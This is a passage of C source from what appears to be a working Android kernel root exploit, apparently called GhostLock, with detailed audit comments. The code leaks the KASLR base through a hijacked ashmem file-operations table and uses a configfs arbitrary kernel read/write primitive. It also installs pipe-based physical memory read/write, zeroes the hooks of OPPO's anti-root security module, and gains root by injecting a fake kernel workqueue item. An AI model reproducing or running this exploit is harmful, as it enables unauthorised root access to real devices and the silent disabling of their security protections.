   * Publish the resolved offset so refresh_fake_fops_text() fills the same
   * slot the real table uses (AUDIT L1).
   */
  if (show_off_used != (int)fops_show_fdinfo_off) {
    pr_info("leak_kb: fake fops show_fdinfo slot moved 0x%zx -> 0x%x\n",
            fops_show_fdinfo_off, show_off_used);
    fsync(STDERR_FILENO);
    fops_show_fdinfo_off = (size_t)show_off_used;
  }

  pr_info("leak_kb open=%016llx ioctl=%016llx mmap=%016llx release=%016llx "
          "show=%016llx alias=%016zx\n",
          (unsigned long long)kaslr_open_ptr,
          (unsigned long long)kaslr_ioctl_ptr,
          (unsigned long long)kaslr_mmap_ptr,
          (unsigned long long)kaslr_release_ptr,
          (unsigned long long)kaslr_show_fdinfo_ptr, kaslr_fops_alias);

  /*
   * Core slots must be kernel text. show_fdinfo may be NULL on some builds
   * (PKJ110 live: open/ioctl/mmap/release valid, show=0).
   */
  if (!is_kernel_ptr(kaslr_open_ptr) || !is_kernel_ptr(kaslr_ioctl_ptr) ||
      !is_kernel_ptr(kaslr_mmap_ptr) || !is_kernel_ptr(kaslr_release_ptr)) {
    kaslr_step = 1;
    pr_warning("leak_kb step=1 non-kernel ptrs\n");
    return 0;
  }
  if (kaslr_show_fdinfo_ptr && !is_kernel_ptr(kaslr_show_fdinfo_ptr)) {
    kaslr_step = 1;
    pr_warning("leak_kb step=1 show_fdinfo bad ptr\n");
    return 0;
  }

  /* True base from fops OPEN slot (overrides FORCE/perf guess). */
  {
    uint64_t base_from_open =
        kaslr_open_ptr - (ASHMEM_OPEN - KIMAGE_TEXT_BASE);
    kaslr_base = base_from_open;
    kaslr_slide = kaslr_base - KIMAGE_TEXT_BASE;
    kaslr_done = 1;
  }
  kaslr_expected_ioctl = text_addr(ASHMEM_IOCTL);
  kaslr_expected_mmap = text_addr(ASHMEM_MMAP);
  kaslr_expected_release = text_addr(ASHMEM_RELEASE);
  kaslr_expected_show_fdinfo = text_addr(ASHMEM_SHOW_FDINFO);

  {
    int abs_ok =
        (kaslr_ioctl_ptr == kaslr_expected_ioctl &&
         kaslr_mmap_ptr == kaslr_expected_mmap &&
         kaslr_release_ptr == kaslr_expected_release &&
         (!kaslr_show_fdinfo_ptr ||
          kaslr_show_fdinfo_ptr == kaslr_expected_show_fdinfo));
    if (!abs_ok) {
      int64_t d_io = (int64_t)(kaslr_ioctl_ptr - kaslr_open_ptr);
      int64_t d_mm = (int64_t)(kaslr_mmap_ptr - kaslr_open_ptr);
      int64_t d_re = (int64_t)(kaslr_release_ptr - kaslr_open_ptr);
      int64_t e_io = (int64_t)(ASHMEM_IOCTL - ASHMEM_OPEN);
      int64_t e_mm = (int64_t)(ASHMEM_MMAP - ASHMEM_OPEN);
      int64_t e_re = (int64_t)(ASHMEM_RELEASE - ASHMEM_OPEN);
      pr_warning("leak_kb step=2 abs mismatch open_base=%016zx "
                 "d_io=%lld want=%lld d_mm=%lld want=%lld d_re=%lld want=%lld\n",
                 kaslr_base, (long long)d_io, (long long)e_io, (long long)d_mm,
                 (long long)e_mm, (long long)d_re, (long long)e_re);
      if (d_io == e_io && d_mm == e_mm && d_re == e_re) {
        pr_info("leak_kb soft-OK via open_ptr+delta (base=%016zx)\n",
                   kaslr_base);
      } else {
        kaslr_done = 0;
        kaslr_step = 2;
        return 0;
      }
    }
  }

  if (!refresh_fake_fops_text(fd)) {
    kaslr_done = 0;
    kaslr_step = 3;
    pr_warning("leak_kb step=3 refresh_fake_fops_text failed\n");
    return 0;
  }

  kaslr_step = 0;
  pr_info("leak_kb OK base=%016zx slide=%016zx\n", kaslr_base, kaslr_slide);
  return 1;
}

static int hexnib(int c) {
  if (c >= '0' && c <= '9') return c - '0';
  if (c >= 'a' && c <= 'f') return c - 'a' + 10;
  if (c >= 'A' && c <= 'F') return c - 'A' + 10;
  return -1;
}

/* parse "xxxxxxxx-xxxx-..." into 16 bytes; returns 0 on success */
static int parse_uuid_view(const char *v, unsigned char *out) {
  int n = 0;
  for (const char *p = v; *p && n < 32; p++) {
    if (*p == '-') continue;
    int hi = hexnib(p[0]);
    int lo = p[1] ? hexnib(p[1]) : -1;
    if (hi < 0 || lo < 0) return -1;
    out[n / 2] = (unsigned char)((hi << 4) | lo);
    n += 2;
    p++;
  }
  return n == 32 ? 0 : -1;
}

int restore_slide_boot_id(int fd) {
  /* The slide writeback changes the boot-id bytes before the rest of the
   * chain runs.  Restore the pre-leak UUID through the already-open fake-fops
   * fd, without dereferencing sysctl table pointers or scanning vmalloc/slab.
   * A failed repair remains non-blocking so the root path is preserved. */
  char view[64] = {0};
  int vf = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  int view_errno = 0;
  if (vf >= 0) {
    ssize_t vn = read(vf, view, sizeof(view) - 1);
    view_errno = errno;
    close(vf);
    view[vn > 0 ? vn : 0] = '\0';
  } else {
    view_errno = errno;
  }
  int view_valid = view[0] != '\0' && strlen(view) >= 36 && view[14] == '4' &&
                   (view[19] == '8' || view[19] == '9' || view[19] == 'a' ||
                    view[19] == 'b' || view[19] == 'A' || view[19] == 'B');
  /* AUDIT R42 (G1): 删除仅凭 UUID 形状就 return 1 的提前返回。
   * 有 snapshot 时只有与 slide_true_bootid 完全一致且走统一修复验证后才
   * 认成功；无 snapshot 同样进入统一修复流程。 */
  if (view_valid) {
    pr_info("boot_id 当前为合法 v4 UUID 形状 [%s]，继续核对/修复\n", view);
  }
  unsigned char cur[16] = {0}; /* AUDIT R42 (G2): 初始化，避免脏栈数据 */
  int have_cur = parse_uuid_view(view, cur) == 0;
  if (!have_cur) {
    memset(cur, 0, sizeof(cur));
  }
  pr_info("slide boot_id polluted view=[%s] have_cur=%d verrno=%d\n", view,
          have_cur, view_errno);

  unsigned char uu[16];
  int have_snapshot = slide_true_bootid_len >= 36 &&
                      parse_uuid_view(slide_true_bootid, uu) == 0;
  if (have_snapshot) {
    pr_info("slide boot_id repair using pre-leak snapshot [%s]\n",
            slide_true_bootid);
  } else {
    /*
     * AUDIT A-8 (round 25, 2026-12-12): this used to say the /proc equality
     * check "will use UUID-shape only". UUID shape is NOT accepted as
     * evidence any more — without a snapshot the repair cannot be confirmed
     * and restore_slide_boot_id() reports failure (see the verdict block
     * below). Only the render-slot writeback check remains positive proof.
     */
    pr_warning("slide boot_id repair: no valid pre-leak snapshot; the /proc "
               "re-read cannot confirm the repair (slot writeback only)\n");
  }

  int fixed = 0;

  /* run188/186/187 live-evidence repair (NO scanning — run188 proved a
   * .data window scan panics the device after ~367 configfs reads).
   *
   * Damage model (fully self-consistent with every captured read):
   *   slide_parent = loggers[1] slot (kimage+0x2102698, SLIDE_LOGGERS_0_1)
   *   slide_left   = random_table+0x108 (kimage+0x22294e8) — the slot whose
   *                  value /proc boot_id renders through (the leak channel:
   *                  rendering the loggers array leaks loggers[0]=nfulnl).
   * GhostLock writes:
   *   1) *(0x22294e8) = slide_parent   → /proc renders the loggers array
   *   2) *(0x2102698) = slide_left     → nfnetlink loggers[1] now points
   *      into the sysctl table — EVERY newly-forked process that touches
   *      nfnetlink walks a wrong-type pointer (this is the app-kill root
   *      cause; old processes never re-read the table, hence they live).
   * Repair (two exact 8-byte writes, values from the ksyms dump):
   *   1) kimage+0x22294e8 ← &sysctl_bootid (kimage+0x236a0d8; run188 proved
   *      that static buffer still holds the TRUE pre-leak UUID)  → /proc
   *      renders the true boot UUID again.
   *   2) kimage+0x2102698 ← 0 (loggers[1] = NULL, the registered-logger
   *      free state; NULL is handled safely by nfnetlink lookups). */
  /*
   * AUDIT A-4b (round 21, 2026-12-12): the block above used to be gated on
   * kaslr_done, i.e. the repair only ran when the SLIDE SUCCEEDED. That is
   * exactly backwards for the failure mode that caused the 2026-12-12
   * incident: slide DEGRADES the boot_id on every attempt (the consumer lands
   * the destructive store before the leak is validated) but only sets
   * kaslr_done once it also extracts a good pointer. So a slide whose leak is
   * rejected — captured on-device as
   *
   *     slide IMMEDIATE boot_id value=[00000000-0000-0000-e894-222a80ffffff]
   *     slide bad leaked pointer=0000000000000000 (boot_id not overwritten)
   *     slide attempt 1 failed n=0 status=256 exit=1
   *
   * leaves /proc polluted with kaslr_done == 0, and the old code then skipped
   * the repair entirely. Every later app start crashes until reboot.
   *
   * The repair does NOT actually need KASLR. All three slots are reachable
   * through the P0 physmap alias, which is a COMPILE-TIME constant
   * (P0_DATA_ALIAS_CONST): the alias of a kernel-image address depends only on
   * that address's offset from KIMAGE_TEXT_BASE, not on the randomized base.
   * Cross-checked against the incident log, every address matches exactly:
   *     render_slot   ffffff802a2294e8 == P0 alias of 0x22294e8
   *     loggers1      ffffff802a102698 == P0 alias of 0x2102698
   *     sysctl_bootid ffffff802a36a0d8 == P0 alias of 0x236a0d8
   *
   * So: use kaslr_base when it is known (canonical mapping, cheapest), and the
   * P0 alias otherwise. Both name the same physical bytes.
   *
   * AUDIT A-4c (round 25, 2026-12-12): even that "prefer kaslr_base when it is
   * known" split is unsafe, and it is now gone. kaslr_base is derived from the
   * same possibly-bogus leak that this repair exists to clean up after; a wrong
   * base turned a CORRECT 8-byte store at a compile-time-known physmap address
   * into a WILD 8-byte write anywhere in the direct map — far worse than the
   * pollution it was trying to fix. Since the P0 alias is a compile-time
   * constant that names the same physical bytes for any KASLR slide, use it
   * unconditionally; the path no longer depends on kaslr_done at all.
   */
  {
    /*
     * common.h already defines the physmap aliases (SLIDE_BOOTID_DATA,
     * SLIDE_SYSCTL_BOOTID, SLIDE_LOGGERS_0_1) — use them instead of spelling
     * out p0_data_alias(..._IMAGE), so this site cannot drift from the macros
     * the slide stage itself uses.
     */
    const uintptr_t render_slot = (uintptr_t)SLIDE_BOOTID_DATA;
    const uintptr_t sysctl_bootid = (uintptr_t)SLIDE_SYSCTL_BOOTID;
    const uintptr_t loggers1 = (uintptr_t)SLIDE_LOGGERS_0_1;
    pr_info("slide boot_id repair path=p0-alias(unconditional) "
            "render_slot=%016zx loggers1=%016zx sysctl_bootid=%016zx "
            "kaslr_done=%d\n",
            (size_t)render_slot, (size_t)loggers1, (size_t)sysctl_bootid,
            kaslr_done);
    fsync(STDERR_FILENO);

    uint64_t cur_render = 0;
    uint64_t cur_l1 = 0;
    configfs_read_once(fd, render_slot, &cur_render, 8);
    configfs_read_once(fd, loggers1, &cur_l1, 8);
    pr_info("slide boot_id repair pre: render_slot=%016zx val=%016llx "
            "(want loggers1 ptr); loggers1 val=%016llx\n",
            (size_t)render_slot, (unsigned long long)cur_render,
            (unsigned long long)cur_l1);

    /* Repair 2 first: loggers[1] ← 0 (stop nfnetlink from walking the
     * bogus table pointer before anything else runs). */
    uint64_t zero = 0;
    ssize_t w2 = configfs_write_once(fd, loggers1, &zero, 8);
    uint64_t chk2 = 1;
    configfs_read_once(fd, loggers1, &chk2, 8);
    pr_info("slide boot_id repair loggers1 zero w=%zd now=%016llx\n", w2,
            (unsigned long long)chk2);
    if (w2 == 8 && chk2 == 0) {
      fixed++;
    }

    /* Repair 1: render slot ← &sysctl_bootid (true UUID buffer). */
    uint64_t want_ptr = (uint64_t)sysctl_bootid;
    ssize_t w1 = configfs_write_once(fd, render_slot, &want_ptr, 8);
    uint64_t chk1 = 0;
    configfs_read_once(fd, render_slot, &chk1, 8);
    pr_info("slide boot_id repair render_slot w=%zd now=%016llx "
            "want=%016llx\n",
            w1, (unsigned long long)chk1, (unsigned long long)want_ptr);
    if (w1 == 8 && chk1 == want_ptr) {
      fixed++;
      memcpy(&slide_bootid_before, cur, 8);
      memcpy(&slide_bootid_after, &chk1, 8);
      slide_bootid_restore_ret = (int)w1;
    }

    /* AUDIT R42 (G3): 防御 sysctl_bootid 静态缓冲区本体被写脏——有 snapshot
     * 时把原 UUID 的 16 字节也写回并读回核对。 */
    if (have_snapshot) {
      ssize_t wu = configfs_write_once(fd, sysctl_bootid, uu, sizeof(uu));
      unsigned char chk_uu[16] = {0};
      ssize_t ru = configfs_read_once(fd, sysctl_bootid, chk_uu, sizeof(chk_uu));
      int uu_ok = (wu == (ssize_t)sizeof(uu) &&
                   ru == (ssize_t)sizeof(chk_uu) &&
                   memcmp(chk_uu, uu, sizeof(uu)) == 0);
      pr_info("slide boot_id sysctl_bootid write w=%zd r=%zd uu_ok=%d\n",
              wu, ru, uu_ok);
      if (uu_ok) {
        fixed++;
      }
    }
  }
  pr_info("slide boot_id direct fixed=%d\n", fixed);

  /* authoritative /proc re-check: after repair 1, /proc must render the
   * TRUE pre-leak UUID (the static sysctl_bootid buffer kept it). */
  char view2[64] = {0};
  int vf2 = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (vf2 >= 0) {
    ssize_t vn = read(vf2, view2, sizeof(view2) - 1);
    close(vf2);
    view2[vn > 0 ? vn : 0] = '\0';
  }
  int final_ok = 0;
  /*
   * AUDIT A-8 (round 25, 2026-12-12): the verdict must not be shape-only.
   *
   * THE primary positive evidence that the repair landed is the slot
   * writeback check above — configfs_write_once() returned 8 and the read
   * back of render_slot == want_ptr (&sysctl_bootid), which is what makes
   * `fixed` reach 2. That is a real observation of the repaired slot.
   *
   * The /proc re-read is only CONFIRMATION, and it can only confirm against
   * the pre-leak snapshot: without a snapshot, "the rendered string parses
   * as a version-4 UUID" is satisfied by ANY boot_id-shaped output, including
   * one still rendered from a polluted slot (a partially-fixed /proc keeps
   * the version/variant nibbles; only the byte payload differs). The old code
   * claimed success on exactly that shape test, and additionally overrode the
   * verdict with `final_ok = fixed > 0` when the re-read failed with
   * EACCES/EPERM — i.e. it reported success precisely when it could not check.
   * Both are gone: no snapshot ⇒ unconfirmed ⇒ return 0 with a loud warning.
   */
  if (have_snapshot && fixed >= 3) {
    /* view2 must equal the snapshotted true UUID */
    final_ok = strncmp(view2, slide_true_bootid, 36) == 0;
    if (!final_ok) {
      pr_warning("slide boot_id repair UNCONFIRMED: /proc re-read [%s] != "
                 "pre-leak snapshot [%s]\n", view2, slide_true_bootid);
      fsync(STDERR_FILENO);
    }
  } else if (!have_snapshot) {
    pr_warning("slide boot_id repair UNCONFIRMED: no pre-leak snapshot — "
               "the /proc re-read [%s] is shape-only evidence and cannot "
               "confirm the repair (reporting failure)\n", view2);
    fsync(STDERR_FILENO);
  } else {
    pr_warning("slide boot_id repair INCOMPLETE: fixed=%d/3 (slot or static "
               "buffer writeback not verified)\n", fixed);
    fsync(STDERR_FILENO);
  }
  pr_success("【boot_id修复】fixed=%d final=%d\n", fixed, final_ok);
  return fixed >= 3 && final_ok; /* AUDIT R42 (G) */
}

/*
 * AUDIT H-1 (round 30, 2026-12-26): neutralizing secureguard breaks the
 * Swordfish AOT `--oat-fd` path, so every app launched while
 * persist.sys.swordfish.* is still 1 may crash. The mitigation (the su
 * watcher, or the root script's own SF_ENABLE=1 branch) is OPT-IN: only
 * GHOSTLOCK_SWORDFISH exactly "1" with GHOSTLOCK_NO_SWORDFISH not starting
 * with '1' turns it on (same predicate as fork_swordfish_watcher and the
 * script's sf_on). When this run attempted secureguard neutralization and
 * the mitigation will NOT run, emit a stable machine-greppable marker plus
 * an explicit reboot requirement. tools/start.sh greps `[!!] H-1:` from the
 * run segment.
 *
 * sg_ok=0 means the zeroing floor was not met (or the module could not be
 * read): some hooks may still be active, so that is not a clean state
 * either.
 */
static void warn_h1_swordfish_mitigation_off(int sg_ok) {
  pr_warning("[!!] H-1: secureguard %s (sg_ok=%d) while SWORDFISH mitigation "
             "is OFF — GHOSTLOCK_SWORDFISH is not exactly 1 (or "
             "GHOSTLOCK_NO_SWORDFISH starts with 1), so the su watcher will "
             "not run and persist.sys.swordfish.* props may still be 1; apps "
             "launched after this run can crash. REBOOT REQUIRED. (Or enable "
             "GHOSTLOCK_SWORDFISH=1 with GHOSTLOCK_MAGICA=1 to zero both "
             "props.)\n",
             sg_ok ? "neutralized" : "neutralization INCOMPLETE", sg_ok);
  fsync(STDERR_FILENO);
}

int install_child_root(int fd) {
  /*
   * pipe_physrw is REQUIRED: configfs arb-RW (via copy_to_iter) triggers
   * HARDENED_USERCOPY / KASAN_HW_TAGS panic on slab objects (task_struct,
   * cred). pipe_physrw goes through splice/page_cache, bypassing that check.
   */
  pr_success("【5/7 pipe物理读写】开始\n");
  fsync(STDERR_FILENO);
  int pipe_ok = install_pipe_physrw(fd);
  fsync(STDERR_FILENO);
  if (!pipe_ok) {
    /*
     * AUDIT C-3 (round 2, 2026-12-05): pr_error() here exited the process from
     * inside try_cfi_stage, i.e. with *ashmem_misc.fops still == fake_fops, and
     * it also made the PIPE_MAX_ATTEMPTS retry ladder unreachable. Return 0 so
     * the caller retries / falls through to the verified restore.
     */
    pr_warning("【失败 5/7 pipe物理读写】安装失败 — 返回给调用方重试/恢复\n");
    fsync(STDERR_FILENO);
    return 0;
  }
  pr_success("【5/7 pipe物理读写】成功\n");
  /* Neutralize the OPPO oplus_secure_guard_new anti-root module FIRST:
   * it hooks execveat + set*uid/gid via kprobes and kills suspicious
   * processes (the KSU daemon re-exec, newly spawned root apps) and
   * reports to qsguard. Zero its kprobe/kretprobe handler pointers so
   * every hook becomes a no-op — before the UMH spawns anything. */
  /* round 30 (H-1): remember whether neutralization was attempted and how
   * it went, so the H-1 warning below can say whether Swordfish props are
   * being left at 1 against zeroed hooks. */
  int sg_attempted = 0;
  int sg_ok = 0;
  {
    char *nosg = getenv("GHOSTLOCK_NO_SECUREGUARD");
    if (!(nosg && nosg[0] == '1')) {
      pr_success("【6/7 secureguard中和】开始\n");
      fsync(STDERR_FILENO);
      sg_attempted = 1;
      sg_ok = neutralize_secureguard(fd);
      if (sg_ok) {
        pr_success("【6/7 secureguard中和】成功\n");
      } else {
        pr_warning("【6/7 secureguard中和】失败 zeroed=0\n");
      }
      fsync(STDERR_FILENO);
    }
  }
  /* UMH root FIRST (JoinChang ghostlock parity): inject a fake
   * work_struct into system_unbound_wq — the kernel forks our script
   * with ROOT creds. No credential patching, no setuid/setenforce
   * syscall → the ColorOS anti-root hook never sets the tamper tag
   * (no watchdog reboot, no newly-spawned-app kills). Fall back to the
   * cred-patch path only if UMH fails. GHOSTLOCK_NO_UMH=1 forces the
   * old path. */
  {
    char *noumh = getenv("GHOSTLOCK_NO_UMH");
    if (!(noumh && noumh[0] == '1')) {
      int ur = install_umh_root(fd);
      /* round 30 (H-2): ur==1 = script RESULT seen and enforce matched;
       * ur==2 = kernel execve succeeded but RESULT was NOT confirmed in the
       * bounded wait. Both mean the script owns the root path, so the
       * cred-patch fallback MUST NOT run; only ur==1 is success.
       * try_cfi_stage() still restores *ashmem_misc.fops for either, and
       * main.c decides the verdict from umh_root_verified. */
      if (ur == 1 || ur == 2) {
        umh_root_done = 1;
        if (ur == 1) {
          umh_root_verified = 1;
          pr_success("【7/7 获取ROOT】成功\n");
        } else {
          umh_root_verified = 0;
          pr_warning("UMH execve succeeded but RESULT unconfirmed — NOT "
                     "counting as root success (umh_root_verified=0)\n");
        }
        fsync(STDERR_FILENO);
        /* Swordfish watcher gate (round 30 H-1, mirrors fix-umh's
         * predicate): runs only when GHOSTLOCK_SWORDFISH is exactly "1" and
         * GHOSTLOCK_NO_SWORDFISH does not start with '1'. For ur==2 the root
         * script may still be running, so forking the detached watcher is
         * still useful (it only retries setprop); it does NOT upgrade ur==2
         * to success. If it will not run and secureguard was attempted, warn
         * that the props may remain 1. */
        {
          char *sf_env = getenv("GHOSTLOCK_SWORDFISH");
          char *nosf_env = getenv("GHOSTLOCK_NO_SWORDFISH");
          int sf_watch_on = sf_env && strcmp(sf_env, "1") == 0 &&
                            !(nosf_env && nosf_env[0] == '1');
          if (sf_watch_on) {
            fork_swordfish_watcher();
          } else if (sg_attempted) {
            warn_h1_swordfish_mitigation_off(sg_ok);
          }
        }
        return 1;
      }
      if (ur == 0) {
        /*
         * AUDIT C-3 (round 2, 2026-12-05): pr_error() here (exit -1) made the
         * "回退 cred patch" fallback below unreachable — the message lied — and
         * it exited from inside try_cfi_stage with the fake fops table installed.
         * Warn and actually fall through to install_android_root().
         */
        pr_warning("【失败 7/7 获取ROOT】UMH 注入失败，回退 cred patch\n");
      } else {
        /* Defensive: unknown return from install_umh_root — by contract no
         * root path was taken, so treat it like injection failure. */
        pr_warning("【失败 7/7 获取ROOT】install_umh_root 返回未知值 %d — 回退 cred patch\n",
                   ur);
      }
      fsync(STDERR_FILENO);
    } else {
      pr_warning("【7/7 获取ROOT】跳过，改用备用方式\n");
      fsync(STDERR_FILENO);
    }
  }
  /* round 32 (UMH-F1): a failed UMH injection may have left fake work / a
   * linked worklist head / bumped pwq counters on the sprayed page. Never
   * reuse that page and never fall through to the cred patch while it is
   * dirty: stop here and let try_cfi_stage() undo the fops table. */
  if (umh_page_dirty) {
    pr_warning("[!] UMH page dirty — sprayed workqueue page not provably "
               "clean; refusing cred-patch fallback. REBOOT REQUIRED.\n");
    fsync(STDERR_FILENO);
    return 0;
  }
  /* Fallback root path, reachable only with dirty==0: pre-link ur==0 (clean
   * rollback) or GHOSTLOCK_NO_UMH=1. No UMH script / Swordfish watcher ran
   * this run. If secureguard was attempted, props are unchanged — H-1 warn. */
  if (sg_attempted) {
    warn_h1_swordfish_mitigation_off(sg_ok);
  }
  return install_android_root(fd);
}

/* AUDIT R42 (C): 真表判定屏蔽颜色位，同时接受 p0_data_alias 与 canon_addr。 */
static int fops_is_real_table(uint64_t val) {
  uint64_t v = val & FOPS_PTR_MASK;
  if (v == (p0_data_alias(ASHMEM_FOPS) & FOPS_PTR_MASK)) {
    return 1;
  }
  if (kaslr_done && v == (canon_addr(ASHMEM_FOPS) & FOPS_PTR_MASK)) {
    return 1;
  }
  return 0;
}

int try_cfi_stage(void) {
  cfi_attempts++;
  /* Granular crash localization (run127-132: panic between RETURN and
   * "cfi pre_rb" with SKIP_CFI alive). fsync each step: panic discards
   * buffered stderr. */
  pr_success("【4/7 CFI验证】开始\n");
  fsync(STDERR_FILENO);
  /*
   * AUDIT C-4 (2026-12-05): we ONLY reach here because the PI walk already
   * installed *ashmem_misc.fops = fake_fops. If we cannot open the ashmem
   * device we have no configfs write primitive, so the fake table cannot be
   * restored from here. Retry the open (it is transiently flaky under memory
   * pressure) and, if it still fails, mark the stage dirty so the caller
   * must NOT respray/replace the page the live fops pointer refers to.
   */
  int fd = -1;
  for (int i = 0; i < 50; i++) {
    fd = open_ashmem_device();
    if (fd >= 0) {
      break;
    }
    usleep(100000);
  }
  pr_info("cfi step1: open ret=%d errno=%d\n", fd, fd < 0 ? errno : 0);
  fsync(STDERR_FILENO);
  int dirty = 0;

  if (fd < 0) {
    cfi_last_step = 11;
    cfi_last_errno = errno;
    /*
     * No arb-write fd => we cannot restore *ashmem_misc.fops, and the PI walk
     * already installed it. AUDIT C-3 (round 2, 2026-12-05): this used to call
     * pr_error() (exit) right here, so the dirty flag it set was pointless and
     * the process died leaving the kernel with a dangling table. Park instead.
     */
    cfi_dirty_seen = 1;
    pr_warning("cfi: cannot open ashmem to restore fake fops (%d tries) — "
               "page must not be resprayed\n", 50);
    fsync(STDERR_FILENO);
    park_forever("cannot open /dev/ashmem to restore *ashmem_misc.fops after "
                 "the PI walk installed the fake table.");
    return 0; /* unreachable */
  }

  uintptr_t misc_fops = data_addr(ASHMEM_MISC_FOPS);
  uint64_t pre_fops = 0;
  pr_info("cfi step2: pread misc_fops=%016zx len=8\n", (size_t)misc_fops);
  fsync(STDERR_FILENO);
  ssize_t pre_rb = configfs_read_once(
      fd, misc_fops, &pre_fops, sizeof(pre_fops));
  pr_info("cfi pre_rb=%zd pre_fops=%016llx want_fake=%016zx misc_p0=%016zx "
          "parent=%016zx right=%016zx\n",
          pre_rb, (unsigned long long)pre_fops, fake_fops, misc_fops,
          fake_parent, fake_right);
  if (pre_rb != (ssize_t)sizeof(pre_fops)) {
    /*
     * AUDIT C-5 (2026-12-05): a failed READ does not mean the hijack is
     * absent — the previous stage already wrote it. Treat "cannot verify"
     * as dirty so the fail path still attempts a restore.
     */
    fops_before = pre_fops;
    cfi_last_step = 4;
    cfi_last_errno = errno;
    dirty = 1;
    cfi_dirty_seen = 1;
    goto fail;
  }
  /*
   * AUDIT A-6 (round 25, 2026-12-12): the low 2 bits of the slot carry the
   * rbtree colour (see the left-write comment in prepare_pselect_fdsets:
   * "*left = parent|color"), and main.c stores fake_fops | color. Comparing
   * the tagged word with a bare fake_fops misclassified a coloured install
   * as "not hijacked", which then skipped the ENTIRE restore path. Mask the
   * colour bits; fops_before keeps the exact observed word below.
   */
  if ((pre_fops & ~3ULL) != (fake_fops & ~3ULL)) {
    /* Genuinely not hijacked: nothing to restore, respray is safe. */
    fops_before = pre_fops;
    cfi_last_step = 4;
    cfi_last_errno = errno;
    goto fail;
  }
  /* AUDIT R42 (B): pre_rb==8 且槽位确为假表，已验证 fd 的 f_op 可用；赋值给
   * g_fake_fops_fd 供恢复屏障复用。替换旧 fd 时先关旧 fd，不指向已关闭 fd。 */
  if (g_fake_fops_fd >= 0 && g_fake_fops_fd != fd) {
    close(g_fake_fops_fd);
  }
  g_fake_fops_fd = fd;

  /*
   * AUDIT A-7 (round 25, 2026-12-12): PROVEN hijack — the slot above was
   * read back equal to fake_fops, so the kernel is pointing at our sprayed
   * page RIGHT NOW. This must be recorded as dirty HERE, on the observation,
   * not later after the next configfs write succeeds: configfs_write_once()
   * returns short on its 2s SIGALRM EINTR, and the old code only set
   * dirty/cfi_dirty_seen/misc_fops_maybe_fake after that write (see the
   * n != sizeof(payload) branch below). A short write therefore did
   * `goto fail` with dirty == 0, skipping the whole restore/park block, while
   * misc_fops_maybe_fake == 0 made main.c's restore_real_fops_or_park()
   * return immediately → process exits with the kernel still pointing at the
   * sprayed page. Invariant: flag on observation, not on write success.
   */
  dirty = 1;
  cfi_dirty_seen = 1;
  misc_fops_maybe_fake = 1;

  char payload[] = "CFI_FRIENDLY_CONFIGFS_BIN_WRITE_OK";
  ssize_t n =
    configfs_write_once(fd, binwrite_target, payload, sizeof(payload));
  pr_info("cfi write ret=%zd errno=%d\n", n, errno);
  if (n != (ssize_t)sizeof(payload)) {
    cfi_last_step = 1;
    cfi_last_errno = errno;
    goto fail;
  }
  dirty = 1;
  cfi_dirty_seen = 1;

  if (!repair_fake_fops_llseek(fd)) {
    cfi_last_step = 2;
    cfi_last_errno = errno;
    goto fail;
  }

  char readback[sizeof(payload)];
  memset(readback, 0, sizeof(readback));
  ssize_t r =
    configfs_read_once(fd, binwrite_target, readback, sizeof(readback));
  pr_info("cfi read ret=%zd errno=%d\n", r, errno);
  if (r != (ssize_t)sizeof(readback) ||
      memcmp(readback, payload, sizeof(payload)) != 0) {
    cfi_last_step = 3;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t before = 0;
  ssize_t rb = configfs_read_once(fd, misc_fops, &before, sizeof(before));
  fops_before = before;
  /* AUDIT R42 (C1): misc.fops 低位含颜色位，比较假表必须掩码。 */
  if (rb != (ssize_t)sizeof(before) ||
      (before & FOPS_PTR_MASK) != (fake_fops & FOPS_PTR_MASK)) {
    cfi_last_step = 4;
    cfi_last_errno = errno;
    goto fail;
  }

  if (!restore_slide_boot_id(fd)) {
    /* run140 proof: table-scan deref of PAC'd func ptrs crashes device.
     * KASLR leak already succeeded; restore is cosmetic /proc cleanup only.
     * Non-blocking: warn, proceed to root, fix boot_id from root post-exploit. */
    pr_warning("cfi: slide boot_id restore skipped (non-blocking); "
               "/proc boot_id will remain polluted until post-root fix\n");
    fsync(STDERR_FILENO);
    /* continue — do NOT goto fail */
  }

  if (!leak_kernel_base(fd)) {
    cfi_last_step = 9;
    cfi_last_errno = errno;
    goto fail;
  }
  pr_info("cfi: leak_kb OK → pipe physrw (attempts<=%d)\n", PIPE_MAX_ATTEMPTS);
  fsync(STDERR_FILENO);

  int installed = 0;
  pipe_stage_attempts = 0;
  for (int attempt = 0; attempt < PIPE_MAX_ATTEMPTS; attempt++) {
    /* round 32 (UMH-F1): a dirty UMH page must never be reused (no respray /
     * no reset_pipe_attempt); break the retry ladder and go to fail: restore. */
    if (umh_page_dirty) {
      break;
    }
    pipe_stage_attempts++;
    pr_info("cfi: install_child_root attempt=%d/%d\n", attempt + 1,
            PIPE_MAX_ATTEMPTS);
    fsync(STDERR_FILENO);
    if (attempt != 0) {
      reset_pipe_attempt();
    }
    if (install_child_root(fd)) {
      installed = 1;
      break;
    }
    if (umh_page_dirty) {
      pr_warning("cfi: UMH page dirty — stop retry ladder (no page reuse / "
                 "no cred-patch fallback); REBOOT REQUIRED\n");
      fsync(STDERR_FILENO);
      break;
    }
    pr_warning("cfi: install_child_root fail attempt=%d physrw r/w=%d/%d "
               "r64/w64=%d/%d cache_gate=%d\n",
               attempt + 1, physrw_read_ok, physrw_write_ok, physrw_read64_ok,
               physrw_write64_ok, pipe_cache_gate_ok);
    fsync(STDERR_FILENO);
    if (pipe_cache_gate_ok && physrw_read_ok && physrw_write_ok &&
        physrw_read64_ok && physrw_write64_ok) {
      break;
    }
  }

  if (!installed) {
    /*
     * AUDIT C-3 (round 2, 2026-12-05): pr_error() here (exit -1) made the
     * `goto fail` below dead code, so the pipe/root-stage failure — the single
     * most likely failure — skipped the verified restore in the fail: block and
     * exited with *misc.fops still pointing at the sprayed page.
     * Warn and fall through so fail: can do its job.
     */
    cfi_last_step = 8;
    cfi_last_errno = errno;
    pr_warning("cfi: pipe/root stage failed after %d attempts — restoring "
               "*ashmem_misc.fops via the fail path\n", pipe_stage_attempts);
    fsync(STDERR_FILENO);
    goto fail;
  }

  uint64_t original_fops = canon_addr(ASHMEM_FOPS);
  ssize_t restore = configfs_write_once(
      fd, misc_fops, &original_fops, sizeof(original_fops));
  if (restore != (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 5;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t after = 0;
